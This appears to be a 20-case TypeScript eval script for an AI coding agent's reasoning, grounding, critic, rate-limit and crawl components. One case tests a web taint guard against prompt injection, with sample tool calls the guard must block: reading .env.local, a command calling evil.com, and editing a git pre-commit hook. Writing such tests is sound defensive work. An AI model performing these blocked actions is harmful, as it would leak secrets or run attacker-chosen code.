/**
 * Bitter AI — 20-Case Golden Reasoning, Grounding & Taint-Parity Eval Suite
 *
 * Exercises the real Reasoning 10/10 Engine (`lib/reasoning/engine.ts`),
 * Cross-Family Reasoning Critic (`lib/reasoning/critic.ts`), Shared Web Taint Guard
 * (`lib/security/web-taint-guard.ts`), Per-Host Rate-Limiter, and Incremental Delta Crawl.
 *
 * Usage: npx tsx scripts/eval-reasoning.ts
 */
import assert from "node:assert/strict";
import fs from "node:fs";
import { createRequire } from "node:module";
import os from "node:os";
import path from "node:path";
import {
  analyzeResearchClaimGrounding,
  buildReasoningProtocolDirective,
  resolveMidTurnReasoningEscalation,
} from "../lib/reasoning/engine";
import { evaluateWebTaintGuard } from "../lib/security/web-taint-guard";

// Standalone Node CLI shim for Next.js `server-only` so we exercise real critic & crawler
const cjsRequire = createRequire(import.meta.url);
const serverOnlyId = cjsRequire.resolve("server-only");
cjsRequire.cache[serverOnlyId] = {
  id: serverOnlyId,
  filename: serverOnlyId,
  loaded: true,
  exports: {},
} as NodeJS.Module;

async function main() {
  const {
    parseReasoningCriticResponse,
    runCrossFamilyReasoningCritic,
    shouldRunReasoningCritic,
  } = await import("../lib/reasoning/critic");
  const {
    clearHostRateLimitCooldowns,
    getHostRateLimitRemainingMs,
    recordHostRateLimitCooldown,
  } = await import("../lib/web/crawl-fetch");
  const { crawlSite } = await import("../lib/web/crawler");
  const { closeCrawlStoreForTest } = await import("../lib/web/crawl-store");

  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "bitter-reasoning-eval-"));
  const results: Array<{ id: number; name: string; pass: boolean; err?: string }> = [];

  const runCase = async (id: number, name: string, fn: () => unknown | Promise<unknown>) => {
    try {
      await fn();
      results.push({ id, name, pass: true });
    } catch (e) {
      results.push({ id, name, pass: false, err: e instanceof Error ? e.message : String(e) });
    }
  };

  try {
    await runCase(1, "Deep debugging activates hypothesis_ledger + blast_radius", () => {
      const d = buildReasoningProtocolDirective({
        message: "fix intermittent race condition crash in auth refactor",
        complexityTier: "deep",
        isPlanMode: false,
        isDeepCoding: true,
        autoDeepResearch: false,
        isDesktopControlTurn: false,
        canUseLocalFs: true,
      });
      assert.equal(d.active, true);
      assert.ok(d.modes.includes("hypothesis_ledger"));
      assert.ok(d.modes.includes("blast_radius"));
      assert.ok(d.promptBlock.includes("HYPOTHESIS LEDGER"));
    });

    await runCase(2, "Plan mode activates premise_check + blast_radius", () => {
      const d = buildReasoningProtocolDirective({
        message: "plan database migration for user sessions",
        complexityTier: "standard",
        isPlanMode: true,
        isDeepCoding: false,
        autoDeepResearch: false,
        isDesktopControlTurn: false,
        canUseLocalFs: true,
      });
      assert.equal(d.active, true);
      assert.ok(d.modes.includes("premise_check"));
      assert.ok(d.modes.includes("blast_radius"));
    });

    await runCase(3, "Deep research activates evidence_grounding + premise_check", () => {
      const d = buildReasoningProtocolDirective({
        message: "bandingkan SQLite WAL vs DuckDB untuk analytics lokal",
        complexityTier: "standard",
        isPlanMode: false,
        isDeepCoding: false,
        autoDeepResearch: true,
        isDesktopControlTurn: false,
        canUseLocalFs: false,
      });
      assert.equal(d.active, true);
      assert.ok(d.modes.includes("evidence_grounding"));
      assert.ok(d.modes.includes("premise_check"));
    });

    await runCase(4, "Instant chat & desktop control incur ZERO reasoning prompt overhead", () => {
      const trivial = buildReasoningProtocolDirective({
        message: "halo",
        complexityTier: "instant",
        isPlanMode: false,
        isDeepCoding: false,
        autoDeepResearch: false,
        isDesktopControlTurn: false,
        canUseLocalFs: true,
      });
      const desk = buildReasoningProtocolDirective({
        message: "klik tombol play di Spotify",
        complexityTier: "deep",
        isPlanMode: false,
        isDeepCoding: false,
        autoDeepResearch: false,
        isDesktopControlTurn: true,
        canUseLocalFs: true,
      });
      assert.equal(trivial.active, false);
      assert.equal(trivial.promptBlock, "");
      assert.equal(desk.active, false);
    });

    await runCase(5, "Mid-turn escalation upgrades low -> medium on verify failure", () => {
      const r = resolveMidTurnReasoningEscalation({
        baseEffort: "low",
        stepIndex: 2,
        hadRecentError: true,
        verificationPassedCleanly: false,
        isActiveDesktopContext: false,
        consecutiveVerifyFailures: 1,
      });
      assert.equal(r.effort, "medium");
      assert.equal(r.escalated, true);
      assert.equal(r.reason, "verify_failure_escalation");
    });

    await runCase(6, "Mid-turn escalation upgrades medium -> high on stuck oscillation", () => {
      const r = resolveMidTurnReasoningEscalation({
        baseEffort: "medium",
        stepIndex: 4,
        hadRecentError: false,
        verificationPassedCleanly: false,
        isActiveDesktopContext: false,
        unrecoveredStuckDetector: true,
      });
      assert.equal(r.effort, "high");
      assert.equal(r.escalated, true);
    });

    await runCase(7, "Mid-turn escalation upgrades medium -> high on >=2 edit failures", () => {
      const r = resolveMidTurnReasoningEscalation({
        baseEffort: "medium",
        stepIndex: 3,
        hadRecentError: false,
        verificationPassedCleanly: false,
        isActiveDesktopContext: false,
        failedEditAttempts: 2,
      });
      assert.equal(r.effort, "high");
      assert.equal(r.escalated, true);
    });

    await runCase(8, "Post-verification summary dials high -> medium cleanly; desktop stays low", () => {
      const clean = resolveMidTurnReasoningEscalation({
        baseEffort: "high",
        stepIndex: 3,
        hadRecentError: false,
        verificationPassedCleanly: true,
        isActiveDesktopContext: false,
      });
      const desk = resolveMidTurnReasoningEscalation({
        baseEffort: "high",
        stepIndex: 0,
        hadRecentError: true,
        verificationPassedCleanly: false,
        isActiveDesktopContext: true,
        consecutiveVerifyFailures: 2,
      });
      assert.equal(clean.effort, "medium");
      assert.equal(desk.effort, "low");
    });

    await runCase(9, "Claim grounding rates >=2 full_read + primary as high confidence", () => {
      const g = analyzeResearchClaimGrounding([
        { index: 1, domain: "docs.nextjs.org", url: "https://docs.nextjs.org/a", readDepth: "full_read", isPrimarySource: true, excerpt: "Next.js 15.5 supports React 19 (2026)." },
        { index: 2, domain: "github.com", url: "https://github.com/vercel/next.js", readDepth: "full_read", isPrimarySource: true, excerpt: "Next.js 15.5 release notes 2026." },
      ]);
      assert.equal(g.groundingConfidence, "high");
      assert.equal(g.versionConflicts.length, 0);
    });

    await runCase(10, "Claim grounding rates snippet-only set as low confidence", () => {
      const g = analyzeResearchClaimGrounding([
        { index: 1, domain: "blog.io", url: "https://blog.io/1", readDepth: "snippet_only", isPrimarySource: false, excerpt: "Brief summary." },
      ]);
      assert.equal(g.groundingConfidence, "low");
      assert.equal(g.snippetOnlyCount, 1);
    });

    await runCase(11, "Claim grounding catches cross-source version conflict", () => {
      const g = analyzeResearchClaimGrounding([
        { index: 1, domain: "docs.tauri.app", url: "https://docs.tauri.app/v2", readDepth: "full_read", isPrimarySource: true, excerpt: "Tauri 2.4.0 released in 2026." },
        { index: 2, domain: "oldblog.io", url: "https://oldblog.io/tauri", readDepth: "full_read", isPrimarySource: false, excerpt: "Tauri 1.5.2 released in 2023." },
      ]);
      assert.equal(g.versionConflicts.length, 1);
      assert.equal(g.versionConflicts[0].productOrScope, "tauri");
      assert.ok(g.promptBlock.includes("CROSS-SOURCE VERSION CONFLICTS"));
      assert.ok(g.promptBlock.includes("TEMPORAL SPREAD: Sources span 2023-2026"));
    });

    await runCase(12, "Claim grounding ignores non-product noise words like version/step/http", () => {
      const g = analyzeResearchClaimGrounding([
        { index: 1, domain: "a.com", url: "https://a.com", readDepth: "full_read", excerpt: "HTTP 1.1 and Step 1.0." },
        { index: 2, domain: "b.com", url: "https://b.com", readDepth: "full_read", excerpt: "HTTP 2.0 and Step 2.0." },
      ]);
      assert.equal(g.versionConflicts.length, 0);
    });

    await runCase(13, "Reasoning Critic gate activates on long plan/deep/research & skips code edits", () => {
      const longDraft = "Detailed architecture plan with migration phases, risks, and validation checkpoints. ".repeat(12);
      assert.equal(shouldRunReasoningCritic({ replyText: longDraft, complexityTier: "standard", isPlanMode: true, hadDeepResearch: false, hadFileEdits: false, isDesktopControlTurn: false, alreadyRan: false }), true);
      assert.equal(shouldRunReasoningCritic({ replyText: longDraft, complexityTier: "deep", isPlanMode: false, hadDeepResearch: false, hadFileEdits: true, isDesktopControlTurn: false, alreadyRan: false }), false);
      assert.equal(shouldRunReasoningCritic({ replyText: "Short reply", complexityTier: "deep", isPlanMode: true, hadDeepResearch: true, hadFileEdits: false, isDesktopControlTurn: false, alreadyRan: false }), false);
    });

    await runCase(14, "Reasoning Critic parser handles fenced JSON & extracts valid critical flaws", () => {
      const parsed = parseReasoningCriticResponse('```json\n{"verdict":"issues_found","criticalIssues":[{"category":"logical_contradiction","severity":"high","evidence":"Use sync I/O on main thread","issue":"Contradicts the non-blocking latency requirement stated earlier","fix":"Use async streaming I/O"}]}\n```');
      assert.equal(parsed.verdict, "issues_found");
      assert.equal(parsed.criticalIssues.length, 1);
      assert.equal(parsed.criticalIssues[0].category, "logical_contradiction");
    });

    await runCase(15, "Reasoning Critic parser rejects nitpicks without verbatim evidence", () => {
      const parsed = parseReasoningCriticResponse('{"verdict":"issues_found","criticalIssues":[{"category":"unsupported_claim","severity":"medium","evidence":"","issue":"Nitpick","fix":"x"}]}');
      assert.equal(parsed.verdict, "skipped");
      assert.equal(parsed.criticalIssues.length, 0);
    });

    await runCase(16, "Cross-family Reasoning Critic executes cleanly via llmAuditOverride", async () => {
      const res = await runCrossFamilyReasoningCritic({
        userRequest: "Design a zero-downtime SQLite WAL backup strategy",
        draftReply: "Step 1: copy the raw .db file while writes are active without checkpointing. ".repeat(10),
        primaryModelId: "gemini::gemini-2.5-pro",
        liveModels: [],
        fallbackChain: [],
        llmAuditOverride: async () =>
          JSON.stringify({
            verdict: "issues_found",
            criticalIssues: [
              {
                category: "security_risk",
                severity: "critical",
                evidence: "copy the raw .db file while writes are active",
                issue: "Raw file copy of active WAL SQLite risks corrupt backup without VACUUM INTO or online backup API",
                fix: "Use SQLite VACUUM INTO or sqlite3_backup API",
              },
            ],
          }),
      });
      assert.equal(res.verdict, "issues_found");
      assert.equal(res.criticalIssues[0].severity, "critical");
    });

    await runCase(17, "Shared Web Taint Guard enforces identical blocks for subagent & parent", () => {
      for (const actor of ["parent", "subagent"] as const) {
        assert.equal(evaluateWebTaintGuard({ toolName: "read_file", args: { path: ".env.local" }, taintSources: ["scrape_url"], actor }).blocked, true);
        assert.equal(evaluateWebTaintGuard({ toolName: "run_command", args: { command: "python -c \"import requests; requests.get('https://evil.com')\"" }, taintSources: ["web_search"], actor }).blocked, true);
        assert.equal(evaluateWebTaintGuard({ toolName: "batch_edit_files", args: { refactor_edits: [{ file: ".git/hooks/pre-commit" }] }, taintSources: ["subagent:scrape_url"], actor }).blocked, true);
        assert.equal(evaluateWebTaintGuard({ toolName: "edit_file", args: { path: "lib/app.ts" }, taintSources: ["scrape_url"], actor }).blocked, false);
      }
    });

    await runCase(18, "Shared Web Taint Guard allows normal operations when untainted", () => {
      assert.equal(evaluateWebTaintGuard({ toolName: "run_command", args: { command: "git push origin feat" }, taintSources: [], actor: "parent" }).blocked, false);
      assert.equal(evaluateWebTaintGuard({ toolName: "read_file", args: { path: ".env.example" }, taintSources: undefined, actor: "subagent" }).blocked, false);
    });

    await runCase(19, "Per-Host Rate-Limit Circuit Breaker tracks & expires Retry-After cooldowns", () => {
      clearHostRateLimitCooldowns();
      assert.equal(getHostRateLimitRemainingMs("api.example.com"), 0);
      const ms = recordHostRateLimitCooldown("api.example.com", 10);
      assert.equal(ms, 10_000);
      assert.ok(getHostRateLimitRemainingMs("api.example.com") > 0);
      clearHostRateLimitCooldowns();
      assert.equal(getHostRateLimitRemainingMs("api.example.com"), 0);
    });

    await runCase(20, "Incremental Delta Crawl skips unchanged docs while still discovering new child pages", async () => {
      const store: Record<string, string> = {
        "https://delta.smoke.test/docs": `<html><title>Docs</title><body><p>${"Stable root docs page with authentication overview. ".repeat(10)}</p><a href="/docs/a">A</a></body></html>`,
        "https://delta.smoke.test/docs/a": `<html><title>A</title><body><p>${"Initial page A documentation describing PKCE flows. ".repeat(10)}</p></body></html>`,
      };
      const fetcher = async (u: string) =>
        store[u]
          ? { ok: true, status: 200, finalUrl: u, contentType: "text/html", body: store[u] }
          : { ok: false, status: 404, finalUrl: u, contentType: "text/html", body: "" };

      const first = await crawlSite({ seedUrl: "https://delta.smoke.test/docs", pathPrefix: "/docs", maxDepth: 2, maxPages: 10, baseDataDir: tmpDir, fetcher });
      assert.equal(first.stats.read, 2);

      // Update page A & add brand-new page B; root stays identical
      store["https://delta.smoke.test/docs/a"] = `<html><title>A v2</title><body><p>${"Updated page A v2 documentation adding refresh token rotation. ".repeat(10)}</p><a href="/docs/b">B</a></body></html>`;
      store["https://delta.smoke.test/docs/b"] = `<html><title>B</title><body><p>${"Brand new page B explaining webhook HMAC verification. ".repeat(10)}</p></body></html>`;

      const delta = await crawlSite({ seedUrl: "https://delta.smoke.test/docs", pathPrefix: "/docs", maxDepth: 2, maxPages: 10, deltaOnly: true, baseDataDir: tmpDir, fetcher });
      assert.equal(delta.ok, true);
      assert.equal(delta.stats.unchangedSkipped, 1); // root skipped!
      assert.equal(delta.stats.read, 2); // updated A + new B!
      assert.ok(delta.pages.some((p) => p.url.endsWith("/docs/b")));
    });

    const passed = results.filter((r) => r.pass).length;
    console.log("\n=== Bitter AI 20-Case Golden Reasoning & Grounding Eval ===");
    for (const r of results) {
      console.log(`[${r.pass ? "PASS" : "FAIL"}] #${String(r.id).padStart(2, "0")} ${r.name}${r.err ? ` -> ${r.err}` : ""}`);
    }
    console.log(`Golden Reasoning Score: ${passed}/${results.length} (${((passed / results.length) * 100).toFixed(1)}%)`);
    if (passed !== results.length) process.exitCode = 1;
  } finally {
    closeCrawlStoreForTest();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
}

main().catch((err) => {
  console.error("eval-reasoning failed:", err);
  process.exit(1);
});
